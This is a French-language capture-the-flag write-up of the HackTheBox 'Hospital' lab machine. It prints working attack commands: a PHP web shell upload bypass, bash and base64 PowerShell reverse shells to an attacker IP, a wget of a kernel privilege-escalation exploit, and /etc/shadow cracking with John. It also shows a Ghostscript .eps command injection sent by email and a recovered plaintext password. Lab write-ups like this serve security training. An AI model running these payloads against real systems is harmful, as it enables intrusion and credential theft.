---
description: >-
  Hospital HackTheBox Medium Windows machine writeup covering Web enumeration, abusing file_uploads p0wny-shell, Cracking Protected Hash Password, and File command injection type .eps, with practical commands, foothold analysis, and privilege escalation notes.
icon: windows
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Hospital HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/Hospital" %}

{% hint style="warning" %}
**Skills:**

* Web Enumeration
* Abusing file\_uploads outil p0wny-shell
* Cracking Protected Hash Password
* File command injection type .eps
* Domain-Privilege-Escalation
{% endhint %}

## Reconnaissance:

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/image (1716).png" alt=""><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/image (1717).png" alt=""><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :**\
Exploration des ports ouverts et exportation dans le fichier "allPorts" dans le répertoire Nmap :

```bash
nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 10.10.11.241 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (1719).png" alt=""><figcaption></figcaption></figure>

**Analyse des ports ouverts avec extractport :**\
Utilisation de la fonction extractport pour afficher de manière synthétique les ports ouverts et les copier dans le presse-papiers.

<figure><img src="../../../.gitbook/assets/image (1720).png" alt=""><figcaption></figcaption></figure>

**Scan de la version des ports avec Nmap :**\
Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```bash
nmap -sCV -p22,53,88,135,139,389,443,445,464,593,636,1801,2103,2105,2107,2179,3268,3269,3389,5985,6059,6404,6406,6407,6410,6617,6639,8080,9389 10.10.11.241 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (1721).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1722).png" alt=""><figcaption></figcaption></figure>

**Identification de l'Interface du Port 443**

<figure><img src="../../../.gitbook/assets/image (1718).png" alt=""><figcaption></figcaption></figure>

**Identification de l'Interface du Port 8080**

<figure><img src="../../../.gitbook/assets/image (1723).png" alt=""><figcaption></figcaption></figure>

**Création d'Utilisateur:**

Création d'un utilisateur pour établir un accès potentiel à la machine cible

<figure><img src="../../../.gitbook/assets/image (1724).png" alt=""><figcaption></figcaption></figure>

## Vulnerability File Upload:

<figure><img src="../../../.gitbook/assets/image (1731).png" alt=""><figcaption></figcaption></figure>

#### Exploitation initiale:

Tentative d'exploiter une vulnérabilité de téléchargement de fichiers en insérant un fichier PHP malveillant

```php
<?php
system($_GET['cmd'];
?>
```

Le serveur refuse automatiquement les requêtes d'upload de fichiers possédant certaines extensions.

<figure><img src="../../../.gitbook/assets/image (1729).png" alt=""><figcaption></figcaption></figure>

**Interception avec BurpSuite:**

Utilisation de BurpSuite pour intercepter et analyser le trafic afin de comprendre les erreurs d'exploitation

<figure><img src="../../../.gitbook/assets/image (1730).png" alt=""><figcaption></figcaption></figure>

#### Modification de l'extension PHP :

Modifier l'extension du fichier de `.php` à `.phar` dans la variable `filename`, et vous assurer que l'emplacement est accepté avec succès

<figure><img src="../../../.gitbook/assets/image (2052).png" alt=""><figcaption></figcaption></figure>

**Enumeration de Répertoires:**

Utilisation de Gobuster pour identifier les répertoires sur un serveur web et localiser le stockage des images médicales uploadées.

```bash
gobuster dir -u http://10.10.11.241:8080/ -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 20
```

<figure><img src="../../../.gitbook/assets/image (1726).png" alt=""><figcaption></figcaption></figure>

#### Fichier non interpreter:

Le contenu d'un fichier .phar n'est pas interprété.

<figure><img src="../../../.gitbook/assets/image (2053).png" alt=""><figcaption></figcaption></figure>

**Utilisation d'Outil GitHub pour Créer une Shell:**

Utilisation d'un outil provenant d'un projet GitHub pour contourner les restrictions de téléchargement de fichiers PHP et obtenir un accès shell

{% embed url="https://github.com/flozz/p0wny-shell" %}

<figure><img src="../../../.gitbook/assets/image (2054).png" alt=""><figcaption></figcaption></figure>

**Lancement d'une Reverse Shell:**

```bash
/usr/bin/bash -c 'bash -i >& /dev/tcp/10.10.15.18/444 0>&1'
```

Exécution d'une reverse shell pour établir un accès interactif à la machine cible et obtenir un contrôle total.

<figure><img src="../../../.gitbook/assets/image (2055).png" alt=""><figcaption></figcaption></figure>

#### Une fois que vous avez accès au serveur Linux, voici les commandes à effectuer pour le traitement en terminal :

```bash
script /dev/null -c bash
#contrôle Z

stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

## Surmonter les privileges (serveur Linux):

**Identification de la version du système d'exploitation :**\
Utiliser la commande `cat /etc/os-release` pour vérifier la version du système, noter la présence d'une ancienne version d'Ubuntu ("23.04").

<figure><img src="../../../.gitbook/assets/image (1705).png" alt=""><figcaption></figcaption></figure>

#### **Téléchargement du script pour lever les privilèges:**

Télécharger le script depuis [github ](https://github.com/g1vi/CVE-2023-2640-CVE-2023-32629?source=post_page-----ce86940a895f--------------------------------)qui permet de lever les privilèges :

```bash
wget https://raw.githubusercontent.com/g1vi/CVE-2023-2640-CVE-2023-32629/main/exploit.sh
```

<figure><img src="../../../.gitbook/assets/image (1706).png" alt=""><figcaption></figcaption></figure>

#### **Extraction des mots de passe hashés :** Extraire les mots de passe hashés du fichier `/etc/shadow`.

<figure><img src="../../../.gitbook/assets/image (1707).png" alt=""><figcaption></figcaption></figure>

**Crackage des mots de passe :**

Utiliser l'outil John the Ripper avec une liste de mots de passe connue pour cracker les mots de passe :

```bash
john -w:/usr/share/wordlists/rockyou.txt hash.txt
```

<figure><img src="../../../.gitbook/assets/image (1708).png" alt=""><figcaption></figcaption></figure>

## Vulnerability : Injection de fichiers .eps

#### Tester les informations d'identification sur le site accessible via le port 443.

<figure><img src="../../../.gitbook/assets/image (1709).png" alt=""><figcaption></figcaption></figure>

**Découverte d'une boîte mail restreinte :**

Découvrir une boîte mail qui veut recevoir un design au format .eps.

<figure><img src="../../../.gitbook/assets/image (1710).png" alt=""><figcaption></figcaption></figure>

**Exploitation de Ghostscript via un fichier .eps :**

Utilisation d'un [exploit ](https://github.com/jakabakos/CVE-2023-36664-Ghostscript-command-injection/blob/main/CVE_2023_36664_exploit.py)GitHub basé sur [ghostscript](https://github.com/jakabakos/CVE-2023-36664-Ghostscript-command-injection/blob/main/CVE_2023_36664_exploit.py) pour exécuter du code malveillant via une extension de fichier .eps.

<figure><img src="../../../.gitbook/assets/image (1659).png" alt=""><figcaption></figcaption></figure>

#### Utilisation de [RevShells ](https://www.revshells.com/)pour créer le payload PowerShell :

<figure><img src="../../../.gitbook/assets/image (1658).png" alt=""><figcaption></figcaption></figure>

#### Injection du payload dans le fichier .eps :

Utilisation de la commande pour injecter le payload avec la reverse shell dans le fichier .eps.

{% code fullWidth="true" %}
```bash
python3 exploit.py --inject --payload "powershell -e JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAEMAUABDAGwAaQBlAG4AdAAoACIAMQAwAC4AMQAwAC4AMQA2AC4AMgAiACwANAA0ADQANAApADsAJABzAHQAcgBlAGEAbQAgAD0AIAAkAGMAbABpAGUAbgB0AC4ARwBlAHQAUwB0AHIAZQBhAG0AKAApADsAWwBiAHkAdABlAFsAXQBdACQAYgB5AHQAZQBzACAAPQAgADAALgAuADYANQA1ADMANQB8ACUAewAwAH0AOwB3AGgAaQBsAGUAKAAoACQAaQAgAD0AIAAkAHMAdAByAGUAYQBtAC4AUgBlAGEAZAAoACQAYgB5AHQAZQBzACwAIAAwACwAIAAkAGIAeQB0AGUAcwAuAEwAZQBuAGcAdABoACkAKQAgAC0AbgBlACAAMAApAHsAOwAkAGQAYQB0AGEAIAA9ACAAKABOAGUAdwAtAE8AYgBqAGUAYwB0ACAALQBUAHkAcABlAE4AYQBtAGUAIABTAHkAcwB0AGUAbQAuAFQAZQB4AHQALgBBAFMAQwBJAEkARQBuAGMAbwBkAGkAbgBnACkALgBHAGUAdABTAHQAcgBpAG4AZwAoACQAYgB5AHQAZQBzACwAMAAsACAAJABpACkAOwAkAHMAZQBuAGQAYgBhAGMAawAgAD0AIAAoAGkAZQB4ACAAJABkAGEAdABhACAAMgA+ACYAMQAgAHwAIABPAHUAdAAtAFMAdAByAGkAbgBnACAAKQA7ACQAcwBlAG4AZABiAGEAYwBrADIAIAA9ACAAJABzAGUAbgBkAGIAYQBjAGsAIAArACAAIgBQAFMAIAAiACAAKwAgACgAcAB3AGQAKQAuAFAAYQB0AGgAIAArACAAIgA+ACAAIgA7ACQAcwBlAG4AZABiAHkAdABlACAAPQAgACgAWwB0AGUAeAB0AC4AZQBuAGMAbwBkAGkAbgBnAF0AOgA6AEEAUwBDAEkASQApAC4ARwBlAHQAQgB5AHQAZQBzACgAJABzAGUAbgBkAGIAYQBjAGsAMgApADsAJABzAHQAcgBlAGEAbQAuAFcAcgBpAHQAZQAoACQAcwBlAG4AZABiAHkAdABlACwAMAAsACQAcwBlAG4AZABiAHkAdABlAC4ATABlAG4AZwB0AGgAKQA7ACQAcwB0AHIAZQBhAG0ALgBGAGwAdQBzAGgAKAApAH0AOwAkAGMAbABpAGUAbgB0AC4AQwBsAG8AcwBlACgAKQA=" --filename file.eps
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (1661).png" alt=""><figcaption></figcaption></figure>

#### Mise en écoute avec rlwrap:

Configuration de la mise en écoute avec rlwrap pour attendre une connexion entrante.

```bash
rlwrap nc -nlvp 4444
```

#### Envoi du mail avec le fichier EPS malveillant :

<figure><img src="../../../.gitbook/assets/image (1662).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1663).png" alt="" width="563"><figcaption></figcaption></figure>

#### Découverte d'un fichier ghostscript.bat:

Découverte d'un fichier ghostscript.bat contenant le mot de passe de "drbrown" : `chr!$br0wn`

<figure><img src="../../../.gitbook/assets/image (1664).png" alt=""><figcaption></figcaption></figure>

#### Première flag user.txt:

Découverte et récupération de la première flag user.txt.

<figure><img src="../../../.gitbook/assets/image (1665).png" alt=""><figcaption></figcaption></figure>

## Privilege Escalation Active Directory :

#### Privilege Escalation en se dirigeant vers le serveur web XAMPP.

<figure><img src="../../../.gitbook/assets/image (1666).png" alt=""><figcaption></figcaption></figure>

#### Création d'un fichier PHP :

Création d'un fichier PHP contenant le code "this is a test".

```bash
echo "this is a test" > test.php
```

#### Vérification du fonctionnement du serveur web :

Vérification que le serveur web insère correctement le fichier PHP.

<figure><img src="../../../.gitbook/assets/image (1667).png" alt=""><figcaption></figcaption></figure>

#### Réinjection du fichier PHP du projet [p0wny-shell](https://github.com/flozz/p0wny-shell) :

{% embed url="https://github.com/flozz/p0wny-shell" %}

<pre class="language-bash"><code class="lang-bash">python3 -m http.server 8080

<strong>wget http://10.10.16.2:8080/shell.php -o shell.php
</strong></code></pre>

<figure><img src="../../../.gitbook/assets/image (1670).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1671).png" alt=""><figcaption></figcaption></figure>

#### Copie du payload [revershell ](https://www.revshells.com/)dans le terminal pownyshell :

<figure><img src="../../../.gitbook/assets/image (1672).png" alt=""><figcaption></figcaption></figure>

#### Mise en écoute avec rlwrap:

```bash
rlwrap nc -nlvp 4444
```

### Obtention de la flag root.txt :

<figure><img src="../../../.gitbook/assets/image (1674).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1409).png" alt="" width="563"><figcaption></figcaption></figure>
